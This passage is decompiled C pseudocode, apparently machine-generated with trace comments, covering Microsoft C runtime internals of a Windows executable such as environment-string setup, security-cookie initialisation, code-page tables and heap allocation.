      if (*(_BYTE *)v1 != '=') {
        v2++;
      }
      v3 = sub_416cb0(v1);
      v1 += v3 + 1;
    }
    v4 = sub_417059(v2 + 1, 4);
    dword_45c1c8 = v4;
    if (v4 != 0) {
      v5 = dword_45be74;
      if (*(_BYTE *)v5 != 0) {
        while (*(_BYTE *)v5 != 0) {
          v6 = sub_416cb0(v5);
          v7 = v6 + 1;
          if (*(_BYTE *)v5 != '=') {
            v8 = sub_417059(v7, 1);
            *(int *)v4 = v8;
            if (v8 == 0) {
              // never ran
              sub_40e65e(dword_45c1c8);
              dword_45c1c8 = 0;
              v9 = -1;
              return v9;
            }
            v10 = sub_4185a6(v8, v7, v5);
            if (v10 != 0) {
              // never ran
              sub_40f5b9();
            }
            v4 += 4;
          }
          v5 += v6 + 1;
        }
        v5 = dword_45be74;
      }
      sub_40e65e(v5);
      dword_45be74 = 0;
      *(int *)v4 = 0;
      dword_45e0f0 = 1;
      v9 = 0;
      return v9;
    }
  }
  return -1;
}


int __cdecl sub_41243a(int a1)
{

  dword_45c1f0 = a1;
  return a1;
}


int __cdecl sub_412487(void)
{
  unsigned int v1;
  unsigned int thread_id;
  unsigned int process_id;
  unsigned int v4;
  unsigned int v5;
  int v6;
  int var_18 [2];
  int var_10 [2];
  int var_8_1;

  var_10[0] = 0;
  var_10[1] = 0;
  v1 = (*(_DWORD *)&dword_45a210);
  if (v1 == -0x44bf19b2 || (v1 & 0xffff0000U) == 0) {
    GetSystemTimeAsFileTime(var_10);
    var_8_1 = var_10[1] ^ var_10[0];
    thread_id = GetCurrentThreadId();
    var_8_1 ^= thread_id;
    process_id = GetCurrentProcessId();
    var_8_1 ^= process_id;
    QueryPerformanceCounter(var_18);
    v4 = (unsigned int)var_18[1] ^ (unsigned int)var_18[0] ^ (unsigned int)var_8_1 ^ (unsigned int)&var_8_1;
    if (v4 != -0x44bf19b2) {
      // never ran
      if ((v4 & 0xffff0000U) != 0) {
        v5 = (int)&var_8_1;
      }
      else {
        v5 = (v4 | 0x4711) << 16;
        v4 |= v5;
      }
    }
    else {
      // never ran
      v4 = 0xbb40e64fU;
      v5 = (int)&var_8_1;
    }
    (*(_DWORD *)&dword_45a210) = v4;
    dword_45a214 = ~v4;
    return v5;
  }
  v6 = ~(int)v1;
  dword_45a214 = v6;
  return v6;
}


void __cdecl sub_412523(void)
{
  unsigned int v1;
  int v2;

  for (v1 = (unsigned int)&byte_44b004; v1 < (unsigned int)&unk_44b104; v1 += 4) {
    v2 = *(int *)v1;
    if (v2 != 0) {
      // never ran
      (*(code *)v2)();
    }
  }
  return;
}


int __cdecl sub_412563(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int length;

  v1 = GetEnvironmentStringsW();
  if (v1 == 0) {
    return 0;
  }
  v2 = v1;
  if (*(_WORD *)v1 != 0) {
    while (true) {
      v3 = v2 + 2;
      if (*(_WORD *)v3 != 0) {
        v2 = v3;
      }
      else {
        v2 += 4;
        if (*(_WORD *)v2 == 0) {
          break;
        }
      }
    }
  }
  v4 = (v2 - v1 >> 1) + 1;
  v5 = WideCharToMultiByte(0, 0, v1, v4, 0, 0, 0, 0);
  if (v5 != 0) {
    v6 = sub_4170a1(v5);
    if (v6 != 0) {
      length = WideCharToMultiByte(0, 0, v1, v4, v6, v5, 0, 0);
      if (length == 0) {
        // never ran
        sub_40e65e(v6);
        v6 = 0;
      }
      FreeEnvironmentStringsW(v1);
      return v6;
    }
  }
  FreeEnvironmentStringsW(v1);
  v6 = 0;
  return v6;
}


int __cdecl sub_41272b(int a1)
{
  int v1;

  v1 = dword_45e020 ^ dword_45a210;
  if (v1 == 0) {
    // never ran
    return TlsAlloc();
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __cdecl sub_412768(int a1)
{
  int v1;

  v1 = dword_45e028 ^ dword_45a210;
  if (v1 == 0) {
    // never ran
    return TlsGetValue(a1);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __cdecl sub_412787(int a1, int a2)
{
  int v1;

  v1 = dword_45e02c ^ dword_45a210;
  if (v1 == 0) {
    // never ran
    return TlsSetValue(a1, a2);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v1)(0, 0, a1, a2);
}


int __cdecl sub_412837(void)
{
  typedef struct {
    unsigned __int8 unknown_0[44];
    unsigned __int8 f_2c;
    unsigned __int8 unknown_2d[3];
    unsigned __int16 f_30;
    unsigned __int8 unknown_32[18];
  } LocalFrame;
  LocalFrame frame;

  GetStartupInfoW(&frame);
  if ((unsigned __int8)(frame.f_2c & 1) == 0) {
    return 10;
  }
  return frame.f_30;
}


int __cdecl sub_412872(int a1, int a2, int a3)
{
  int v1;

  v1 = dword_45e030 ^ dword_45a210;
  if (v1 != 0) {
    return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int))v1)(0, 0, a1, a2, a3);
  }
  InitializeCriticalSectionAndSpinCount(a1, a2);
  return 1;
}


int __cdecl sub_412bef(int a1)
{

  return SetUnhandledExceptionFilter(a1);
}


int __cdecl sub_412c50(void)
{
  int v1;
  unsigned __int8 v2;
  unsigned __int8 v3;
  int v4;

  if (dword_45e0ec == 0) {
    // never ran
    sub_4162d1();
  }
  v1 = dword_45e0f4;
  if (v1 == 0) {
    // never ran
    v1 = (int)&byte_4438a8;
  }
  v2 = 0;
  while (true) {
    v3 = *(_BYTE *)v1;
    if (v3 <= ' ') {
      if (v3 == 0) {
        return v1;
      }
      if (v2 == 0) {
        break;
      }
    }
    if (v3 == '"') {
      v2 = v2 == 0;
    }
    v4 = sub_4184ec((unsigned int)v3);
    if (v4 != 0) {
      // never ran
      v1++;
    }
    v1++;
  }
  while (*(_BYTE *)v1 != 0 && *(_BYTE *)v1 < '!') {
    // never ran
    v1++;
  }
  return v1;
}


void __cdecl sub_412cb0(_QWORD a1, int a2)
{
  int v1;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_0;
  _BYTE auStack_res8 [4];

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = (int)(unsigned int)_alloca((unsigned int)a2 + 240);
  *(int *)(v1 + 108) = unaff_RBX;
  *(int *)(v1 + 104) = unaff_RSI;
  *(int *)(v1 + 100) = unaff_RDI;
  *(int *)(v1 + 96) = dword_45a210 ^ (int)auStack_res8;
  *(int *)(v1 + 92) = in_stack_0;
  UNRECOVERED(in_stack_0);
}


void __cdecl sub_412cf5(void)
{
  int unaff_RBP;
  int in_stack_0;

  // right only while nothing it calls raises an exception: what it does then is not written
  *(int *)unaff_RBP = in_stack_0;
  UNRECOVERED(in_stack_0);
}


int __cdecl sub_412eec(int a1)
{
  int v1;

  if (*(int *)(a1 * 8 + (int)&dword_45a3f0) == 0) {
    v1 = sub_412f94(a1);
    if (v1 == 0) {
      // never ran
      sub_411217(17);
    }
  }
  return EnterCriticalSection(*(int *)(a1 * 8 + (int)&dword_45a3f0));
}


int __cdecl sub_412f94(int a1)
{
  int v1;
  int v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (dword_45be80 == 0) {
    // never ran
    sub_41153a();
    sub_411597(30);
    sub_4110f4(255);
  }
  if (*(int *)(a1 * 8 + (int)&dword_45a3f0) == 0) {
    v1 = sub_4170a1(24);
    if (v1 == 0) {
      v2 = sub_40f63d();
      *(int *)v2 = 12;
      return 0;
    }
    sub_412eec(10);
    if (*(int *)(a1 * 8 + (int)&dword_45a3f0) != 0) {
      // never ran
      sub_40e65e(v1);
    }
    else {
      sub_412872(v1, 4000, 0);
      *(int *)(a1 * 8 + (int)&dword_45a3f0) = v1;
    }
    sub_413034();
  }
  return 1;
}


int __cdecl sub_413034(void)
{

  return sub_413076(10);
}


int __cdecl sub_41303d(void)
{
  int v1;
  int v2;

  v1 = (int)&dword_45a3f0;
  v2 = (int)&byte_45ca30;
  while (v1 < (int)&off_45a510) {
    if (*(int *)(v1 + 4) == 1) {
      *(int *)v1 = v2;
      sub_412872(v2, 4000, 0);
      v2 += 24;
    }
    v1 += 8;
  }
  return 1;
}


int __cdecl sub_413076(int a1)
{

  return LeaveCriticalSection(*(int *)(a1 * 8 + (int)&dword_45a3f0));
}


int __cdecl sub_415f77(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  _InterlockedExchangeAdd((int *)a1, 1);
  v1 = *(int *)(a1 + 120);
  if (v1 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v1, 1);
  }
  v2 = *(int *)(a1 + 128);
  if (v2 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v2, 1);
  }
  v3 = *(int *)(a1 + 124);
  if (v3 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v3, 1);
  }
  v4 = *(int *)(a1 + 136);
  if (v4 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v4, 1);
  }
  v5 = a1 + 28;
  for (v6 = 6; v6 != 0; v6--) {
    if (*(int *)(v5 - 8) != (int)&byte_45acb4) {
      v7 = *(int *)v5;
      if (v7 != 0) {
        // never ran
        _InterlockedExchangeAdd((int *)v7, 1);
      }
    }
    if (*(int *)(v5 - 12) != 0) {
      // never ran
      v8 = *(int *)(v5 - 4);
      if (v8 != 0) {
        _InterlockedExchangeAdd((int *)v8, 1);
      }
    }
    v5 += 16;
  }
  v9 = *(int *)(a1 + 156) + 176;
  _InterlockedExchangeAdd((int *)v9, 1);
  return v9;
}


int __cdecl sub_4162d1(void)
{

  if (dword_45e0ec != 0) {
    return 0;
  }
  sub_41665f(-3);
  dword_45e0ec = 1;
  return 0;
}


int __cdecl sub_416329(int code_page)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  LocalFrame frame;

  sub_40fd7d(&frame, 0, 0);
  dword_45cb9c = 0;
  if (code_page != -2) {
    if (code_page != -3) {
      if (code_page == -4) {
        // never ran
        dword_45cb9c = 1;
        code_page = *(int *)(frame.f_0 + 4);
      }
    }
    else {
      dword_45cb9c = 1;
      code_page = GetACP();
    }
  }
  else {
    // never ran
    dword_45cb9c = 1;
    code_page = GetOEMCP();
  }
  if (frame.f_c == 0) {
    return code_page;
  }
  v1 = frame.f_8 + 112;
  *(int *)v1 &= 0xfffffffdU;
  return code_page;
}


int __cdecl sub_4163f6(int a1)
{
  int v1;
  int v2;
  int v3;
  unsigned int index;
  int v5;
  unsigned int v6;
  int v7;
  unsigned __int8 v8;
  int v9;
  unsigned int index2;
  int v11;
  unsigned int v12;
  unsigned int v13;
  unsigned int index3;
  unsigned __int16 v15;
  int v16;
  int v17;
  unsigned __int16 v18;
  int v19;
  _BYTE var_51C [6];
  _BYTE var_516 [1294];

  v1 = GetCPInfo(*(int *)(a1 + 4), var_51C);
  if (v1 == 0) {
    v2 = a1 + 281;
    v3 = -97 - v2;
    for (index = 0; index < 256; index++) {
      // never ran
      v5 = v2 + (int)index;
      v6 = (unsigned int)v3 + (unsigned int)v5;
      if (v6 < 0xffffffe0U || v6 > 0xfffffff9U) {
        if (v6 > 25) {
          *(_BYTE *)v5 = 0;
          goto LABEL_416566;
        }
        v7 = a1 + (int)index + 25;
        *(_BYTE *)v7 |= 32;
        v8 = (unsigned __int8)(index - 32);
      }
      else {
        v9 = a1 + (int)index + 25;
        *(_BYTE *)v9 |= 16;
        v8 = (unsigned __int8)(index + 32);
      }
      *(_BYTE *)v5 = v8;
LABEL_416566:
      v2 = a1 + 281;
    }
    return v3;
  }
  for (index2 = 0; index2 < 256; index2++) {
    *(_BYTE *)((int)var_516 + index2 + 1038) = (unsigned __int8)index2;
  }
  *(_BYTE *)((int)var_516 + 0x40e) = ' ';
  for (v11 = (int)var_516; *(_BYTE *)v11 != 0; v11 += 2) {
    // never ran
    v12 = *(_BYTE *)(v11 + 1);
    for (v13 = *(_BYTE *)v11; v13 <= v12 && v13 < 256; v13++) {
      *(_BYTE *)((int)var_516 + v13 + 1038) = ' ';
    }
  }
  sub_41a8ea(0, 1,(int)var_516 + 0x40e, 256,(int)var_516 + 0xe,*(int *)(a1 + 4), 0);
  sub_41a78e(0,*(int *)(a1 + 540), 256,(int)var_516 + 0x40e, 256,(int)var_516 + 0x30e, 256,*(int *)(a1 + 4), 0);
  sub_41a78e(0,*(int *)(a1 + 540), 512,(int)var_516 + 0x40e, 256,(int)var_516 + 0x20e, 256,*(int *)(a1 + 4), 0);
  for (index3 = 0; index3 < 256; index3++) {
    if ((unsigned __int16)(*(_WORD *)((int)var_516 + index3 * 2 + 14) & 1) == 0) {
      v15 = *(_WORD *)((int)var_516 + index3 * 2 + 14);
      v16 = v15;
      if ((unsigned __int16)(v15 & 2) == 0) {
        *(_BYTE *)(a1 + index3 + 281) = 0;
        goto LABEL_416517;
      }
      v17 = a1 + (int)index3 + 25;
      *(_BYTE *)v17 |= 32;
      v16 = (unsigned int)v16 & 0xffffff00U | (unsigned int)*(_BYTE *)((int)var_516 + index3 + 526);
    }
    else {
      v18 = *(_WORD *)((int)var_516 + index3 * 2 + 14);
      v19 = a1 + (int)index3 + 25;
      *(_BYTE *)v19 |= 16;
      v16 = (unsigned int)v18 & 0xffffff00U | (unsigned int)*(_BYTE *)((int)var_516 + index3 + 782);
    }
    *(_BYTE *)(a1 + index3 + 281) = (unsigned __int8)v16;
LABEL_416517:
    ;
  }
  return v16;
}


int __cdecl sub_416588(void)
{
  int v1;
  int v2;
  int v3;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_411c4a();
  if ((*(int *)(v1 + 112) & dword_45aee0) == 0 || *(int *)(v1 + 108) == 0) {
    sub_412eec(13);
    v2 = *(int *)(v1 + 104);
    if (v2 != dword_45abbc) {
      // never ran
      if (v2 != 0) {
        v3 = _InterlockedExchangeAdd((int *)v2,-1);
        if (v3 - 1 == 0 && v2 != (int)&byte_45a998) {
          sub_40e65e(v2);
        }
      }
      *(int *)(v1 + 104) = dword_45abbc;
      v2 = dword_45abbc;
      _InterlockedExchangeAdd((int *)v2, 1);
    }
    sub_416625();
  }
  else {
    // never ran
    v2 = *(int *)(v1 + 104);
  }
  if (v2 != 0) {
    return v2;
  }
  sub_411217(32);
  return v2;
}


int __cdecl sub_416625(void)
{

  return sub_413076(13);
}


int __cdecl sub_41665f(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int index;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_411c4a();
  sub_416588();
  v2 = *(int *)(v1 + 104);
  v3 = sub_416329(a1);
  if (v3 == *(int *)(v2 + 4)) {
    return 0;
  }
  v4 = sub_4170a1(544);
  if (v4 == 0) {
    return -1;
  }
  rep_movsd(v4,*(int *)(v1 + 104), 544);
  *(int *)v4 = 0;
  v5 = sub_416807(v3, v4);
  if (v5 != 0) {
    if (v5 != -1) {
      return v5;
    }
    if (v4 != (int)&byte_45a998) {
      // never ran
      sub_40e65e(v4);
    }
    v6 = sub_40f63d();
    *(int *)v6 = 22;
    return v5;
  }
  v7 = *(int *)(v1 + 104);
  v8 = _InterlockedExchangeAdd((int *)v7,-1);
  if (v8 - 1 == 0) {
    v9 = *(int *)(v1 + 104);
    if (v9 != (int)&byte_45a998) {
      // never ran
      sub_40e65e(v9);
    }
  }
  *(int *)(v1 + 104) = v4;
  _InterlockedExchangeAdd((int *)v4, 1);
  if ((unsigned __int8)(*(_BYTE *)(v1 + 112) & 2) != 0 || (unsigned __int8)((*(_BYTE *)&dword_45aee0) & 1) != 0) {
    return v5;
  }
  sub_412eec(13);
  dword_45cb84 = *(int *)(v4 + 4);
  dword_45cb88 = *(int *)(v4 + 8);
  dword_45cb98 = *(int *)(v4 + 540);
  for (index = 0; index <= 4; index++) {
    v11 = index * 2;
    *(_WORD *)(v11 + (int)&word_45cb8c) = *(_WORD *)(v4 + v11 + 12);
  }
  for (v12 = 0; v12 <= 256; v12++) {
    *(_BYTE *)(v12 + (int)&byte_45a790) = *(_BYTE *)(v12 + v4 + 24);
  }
  for (v13 = 0; v13 <= 255; v13++) {
    *(_BYTE *)(v13 + (int)&byte_45a898) = *(_BYTE *)(v13 + v4 + 281);
  }
  v14 = dword_45abbc;
  v15 = _InterlockedExchangeAdd((int *)v14,-1);
  if (v15 - 1 == 0) {
    // never ran
    v16 = dword_45abbc;
    if (v16 != (int)&byte_45a998) {
      sub_40e65e(v16);
    }
  }
  dword_45abbc = v4;
  _InterlockedExchangeAdd((int *)v4, 1);
  sub_4167d1();
  return v5;
}


int __cdecl sub_4167d1(void)
{

  return sub_413076(13);
}


int __cdecl sub_416807(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  unsigned int v5;
  int v6;
  unsigned int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  unsigned __int8 v18;
  unsigned int v19;
  unsigned int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  int var_1C;
  _BYTE var_16 [14];

  v1 = sub_416329(a1);
  if (v1 != 0) {
    v2 = 0;
    v3 = 0;
    while (v2 < 240) {
      if (*(int *)(v2 + (int)&byte_45abc0) == v1) {
        // never ran
        sub_40f1b0(a2 + 24, 0, 257);
        v4 = v3 * 48;
        for (v5 = 0; v5 < 4; v5++) {
          v6 = v4 + (int)v5 * 8 + (int)&unk_45abd0;
          if (*(_BYTE *)v6 != 0) {
            while (*(_BYTE *)v6 != 0 && *(_BYTE *)(v6 + 1) != 0) {
              v7 = *(_BYTE *)v6;
              while (true) {
                if (v7 > *(_BYTE *)(v6 + 1) || v7 >= 256) {
                  v6 += 2;
                  break;
                }
                v8 = a2 + (int)v7 + 25;
                *(_BYTE *)v8 |= *(_BYTE *)(v5 + (int)&byte_45abb8);
                v7++;
              }
            }
          }
        }
        *(int *)(a2 + 4) = v1;
        *(int *)(a2 + 8) = 1;
        v9 = sub_4162ef(v1);
        *(int *)(a2 + 540) = v9;
        v10 = v4 + (int)&unk_45abc4;
        v11 = a2 + 12;
        v12 = 6;
        while (true) {
          if (v12 == 0) {
            sub_4163f6(a2);
            v13 = 0;
            return v13;
          }
          *(_WORD *)v11 = *(_WORD *)v10;
          v10 += 2;
          v11 += 2;
          v12--;
        }
      }
      else {
        v2 += 48;
        v3++;
      }
    }
    if (v1 != 65000 && v1 != 65001) {
      v14 = IsValidCodePage((unsigned int)(unsigned __int16)v1);
      if (v14 != 0) {
        v15 = GetCPInfo(v1,&var_1C);
        if (v15 != 0) {
          sub_40f1b0(a2 + 24, 0, 257);
          *(int *)(a2 + 4) = v1;
          *(int *)(a2 + 540) = 0;
          v16 = var_1C;
          if (v16 == 0 || v16 == 1) {
            *(int *)(a2 + 8) = 0;
          }
          else {
            // never ran
            v17 = (int)var_16;
            while (*(_BYTE *)v17 != 0) {
              v18 = *(_BYTE *)(v17 + 1);
              if (v18 == 0) {
                break;
              }
              v19 = v18;
              v20 = *(_BYTE *)v17;
              while (true) {
                if (v20 > v19) {
                  v17 += 2;
                  break;
                }
                v21 = a2 + (int)v20 + 25;
                *(_BYTE *)v21 |= 4;
                v20++;
              }
            }
            v22 = a2 + 26;
            v23 = 254;
            while (true) {
              if (v23 == 0) {
                v24 = sub_4162ef(*(int *)(a2 + 4));
                *(int *)(a2 + 540) = v24;
                *(int *)(a2 + 8) = 1;
                break;
              }
              *(_BYTE *)v22 |= 8;
              v22++;
              v23--;
            }
          }
          *(int *)(a2 + 12) = 0;
          *(int *)(a2 + 16) = 0;
          *(int *)(a2 + 20) = 0;
          sub_4163f6(a2);
          v13 = 0;
          return v13;
        }
        if (dword_45cb9c != 0) {
          // never ran
          sub_416397(a2);
          v13 = 0;
          return v13;
        }
      }
    }
    v13 = -1;
    return v13;
  }
  sub_416397(a2);
  return 0;
}


int __cdecl sub_416cb0(unsigned int a1)
{
  unsigned int v1;
  int v2;
  unsigned int v3;
  unsigned int v4;

  v1 = a1;
  if ((a1 & 3) != 0) {
    while ((v1 & 3) != 0) {
      v2 = (int)v1 + 1;
      if (*(_BYTE *)v1 == 0) {
        return v2 - 1 - a1;
      }
      v1 = v2;
    }
  }
  while (true) {
    v3 = *(_DWORD *)v1;
    v2 = (int)v1 + 4;
    if (((v3 ^ v3 + 0x7efefeff) & 0x81010100U) == -0x7efeff00) {
      v1 = v2;
    }
    else {
      v4 = *(_DWORD *)v1;
      if ((unsigned __int8)v4 == 0) {
        return v1 - a1;
      }
      if ((unsigned __int8)(v4 >> 8) == 0) {
        return v1 + 1 - a1;
      }
      if ((v4 & 0xff0000) == 0) {
        return v1 + 2 - a1;
      }
      v1 = v2;
      if ((v4 & 0xff000000U) == 0) {
        break;
      }
    }
  }
  return v2 - 1 - a1;
}


int __cdecl sub_417059(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    v2 = sub_4180fd(a1, a2, 0);
    if (v2 != 0 || dword_45cba4 == 0) {
      break;
    }
    sub_412bfd(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_45cba4) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_4170a1(int a1)
{
  unsigned int v1;
  int v2;
  int v3;

  v1 = 0;
  while (true) {
    v2 = dword_45cba4;
    v3 = sub_40efb1(a1);
    if (v3 != 0 || v2 == 0) {
      break;
    }
    sub_412bfd(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_45cba4) {
      return v3;
    }
    if (v1 == -1) {
      return v3;
    }
  }
  return v3;
}


int __cdecl sub_417255(void)
{
  unsigned int v1;
  int v2;

  for (v1 = 0; v1 < 40; v1 += 4) {
    v2 = EncodePointer(*(int *)(v1 + (int)&dword_45aee4));
    *(int *)(v1 + (int)&dword_45aee4) = v2;
  }
  return v2;
}


__int64 __cdecl sub_417280(int a1, unsigned int a2)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  unsigned int count;
  int v5;
  unsigned int index;
  int v7;
  unsigned int v8;

  v1 = *(int *)(a1 + 60);
  v2 = v1 + a1;
  v3 = *(_WORD *)(v2 + 20);
  count = *(_WORD *)(v2 + 6);
  v5 = v3 + v1 + a1;
  for (index = 0; index < count; index++) {
    v7 = v5 + (int)index * 40;
    v8 = *(_DWORD *)(v7 + 36);
    if (a2 >= v8 && *(_DWORD *)(v7 + 32) + v8 > a2) {
      return CONCAT44(index,(unsigned int)v7 + 24);
    }
  }
  return CONCAT44(index, 0);
}


int __cdecl sub_4172d0(int a1)
{
  int v1;
  __int64 v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_417390(4194304);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = sub_417280(4194304, a1 - 4194304);
  if ((int)v2 == 0) {
    // never ran
    return 0;
  }
  return *(int *)((int)v2 + 36) > -1;
}


int __cdecl sub_417390(int a1)
{
  int v1;

  if (*(_WORD *)a1 != 23117) {
    // never ran
    return 0;
  }
  v1 = *(int *)(a1 + 60) + a1;
  if (*(int *)v1 != 17744) {
    return 0;
  }
  return *(_WORD *)(v1 + 24) == 267;
}


int __cdecl sub_4173f0(int a1)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_4113e5();
  v1 = sub_417434(a1);
  sub_41742e();
  return v1;
}


int __cdecl sub_41742e(void)
{

  return sub_4113ee();
}


int __cdecl sub_417434(int a1)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;

  v1 = DecodePointer(dword_45e0e8);
  v2 = DecodePointer(dword_45e0e4);
  if (v2 >= v1) {
    v3 = v2 - v1;
    if (v3 <= 0xfffffffbU) {
      v4 = sub_41afb1(v1);
      if (v3 + 4 > v4) {
        if (v4 > 2047) {
          // never ran
          v5 = 2048;
        }
        else {
          v5 = v4;
        }
        v6 = (unsigned int)v5 + v4;
        if (v6 >= v4) {
          // never ran
          v7 = sub_4170e8(v1, v6);
          if (v7 != 0) {
            goto LABEL_4174b2;
          }
        }
        v8 = v4 + 16;
        if (v8 < v4) {
          return 0;
        }
        v7 = sub_4170e8(v1, v8);
        if (v7 == 0) {
          return 0;
        }
LABEL_4174b2:
        v9 = EncodePointer(v7);
        dword_45e0e8 = v9;
        v2 = v7 + ((int)v3 >> 2) * 4;
      }
      v10 = EncodePointer(a1);
      *(int *)v2 = v10;
      v11 = EncodePointer(v2 + 4);
      dword_45e0e4 = v11;
      return a1;
    }
  }
  return 0;
}


int __cdecl sub_4174ec(int a1)
{

  return (unsigned int)(sub_4173f0(a1) != 0) - 1;
}


int __cdecl sub_417580(void)
{
  int v1;

  v1 = EncodePointer(sub_417539);
  dword_45cba8 = v1;
  return v1;
}


int __cdecl sub_41776a(int a1)
{

  dword_45cbac = a1;
  return a1;
}


int __cdecl sub_417796(int a1)
{

  dword_45cbb0 = a1;
  dword_45cbb4 = a1;
  dword_45cbb8 = a1;
  dword_45cbbc = a1;
  return a1;
}


int __cdecl sub_417ca3(int a1)
{

  dword_45cbc4 = a1;
  return a1;
}


int __cdecl sub_4180fd(unsigned int a1, unsigned int a2, int a3)
{
  unsigned int v1;
  int v2;
  int v3;

  if (a1 == 0 || a2 <= 0xffffffe0U / a1) {
    v1 = a1 * a2;
    if (v1 == 0) {
      // never ran
      v1 = 1;
    }
    while (true) {
      if (v1 > 0xffffffe0U) {
        v2 = 0;
      }
      else {
        v2 = HeapAlloc(dword_45be80, 8, v1);
        if (v2 != 0) {
          return v2;
        }
      }
      if (dword_45be88 == 0) {
        break;
      }
      v3 = sub_40f783(v1);
      if (v3 == 0) {
        // never ran
        if (a3 == 0) {
          return 0;
        }
        *(int *)a3 = 12;
        return 0;
      }
    }
    if (a3 != 0) {
      // never ran
      *(int *)a3 = 12;
    }
    return v2;
  }
  a3 = sub_40f63d();
  *(int *)a3 = 12;
  return 0;
}


int __cdecl sub_4182d2(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int16 v2;
  int v3;
  LocalFrame frame;

  sub_40fd7d(&frame, 0, a1);
  if ((unsigned __int8)(*(_BYTE *)(frame.f_4 + (unsigned int)a2 + 25) & a4) == 0) {
    if (a3 == 0) {
      v1 = 0;
      goto LABEL_418318;
    }
    v2 = *(_WORD *)(*(int *)(frame.f_0 + 144) + (unsigned int)a2 * 2);
    if ((v2 & a3) == 0) {
      v1 = 0;
      goto LABEL_418318;
    }
  }
  v1 = 1;
LABEL_418318:
  if (frame.f_c == 0) {
    return v1;
  }
  v3 = frame.f_8 + 112;
  *(int *)v3 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_4184ec(int a1)
{

  return sub_4182d2(0, a1, 0, 4);
}


int __cdecl sub_4185a6(int a1, int a2, int a3)
{
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;

  if (a1 != 0 && a2 != 0) {
    if (a3 != 0) {
      v1 = a1 - a3;
      while (a2 != 0) {
        v2 = *(_BYTE *)a3;
        *(_BYTE *)(v1 + a3) = v2;
        if (v2 == 0) {
          break;
        }
        a3++;
        a2--;
      }
      if (a2 != 0) {
        return 0;
      }
      *(_BYTE *)a1 = 0;
      v3 = sub_40f63d();
      v4 = 34;
      *(int *)v3 = v4;
      sub_40f58e();
      return (unsigned __int8)v4;
    }
    *(_BYTE *)a1 = 0;
  }
  v3 = sub_40f63d();
  v4 = 22;
  *(int *)v3 = v4;
  sub_40f58e();
  return (unsigned __int8)v4;
}


int __cdecl sub_41a545(int a1, int a2, unsigned int a3, int a4, int a5, int a6, int a7, unsigned int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[2086];
    int f_826;
    int f_82a;
    int f_82e;
    int f_832;
    int f_836;
    int f_83a;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  unsigned int v8;
  int v9;
  unsigned int v10;
  int v11;
  unsigned int v12;
  int length;
  int v14;
  __int64 v15;
  unsigned int v16;
  unsigned int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  LocalFrame frame;

  if (a5 >= 1) {
    v1 = a5;
    v2 = a4;
    while (v1 != 0) {
      v1--;
      if (*(_BYTE *)v2 == 0) {
        goto LABEL_41a571;
      }
      v2++;
    }
    v1 = -1;
LABEL_41a571:
    v3 = a5 - v1;
    v4 = v3 - 1;
    if (v4 < a5) {
      a5 = v3;
    }
    else {
      a5 = v4;
    }
  }
  if (a8 == 0) {
    // never ran
    a8 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_83a = 0;
  *(__int64 *)((int)&frame + 0x832) = (unsigned int)a5;
  frame.f_82e = a4;
  v5 = (a9 != 0) * 8 + 1;
  frame.f_82a = v5;
  frame.f_826 = a8;
  v6 = MultiByteToWideChar(a8, v5, a4, frame.f_832, frame.f_836, 0);
  if (v6 != 0) {
    if ((int)v6 >= 1) {
      frame.f_83a = -32;
      v7 = 0xffffffe0U / v6;
      if (v7 >= 2) {
        v8 = v6 * 2;
        if (v8 + 8 > v8) {
          v9 = (int)v6 * 2;
          v10 = (unsigned int)v9 + 8;
          if (v10 > 1024) {
            frame.f_83a = v10;
            v11 = sub_40efb1(v10);
            if (v11 == 0) {
              v12 = (int)&frame + 0x83e;
              goto LABEL_41a615;
            }
            *(int *)v11 = 56797;
            v12 = (int)&frame + 0x83e;
          }
          else {
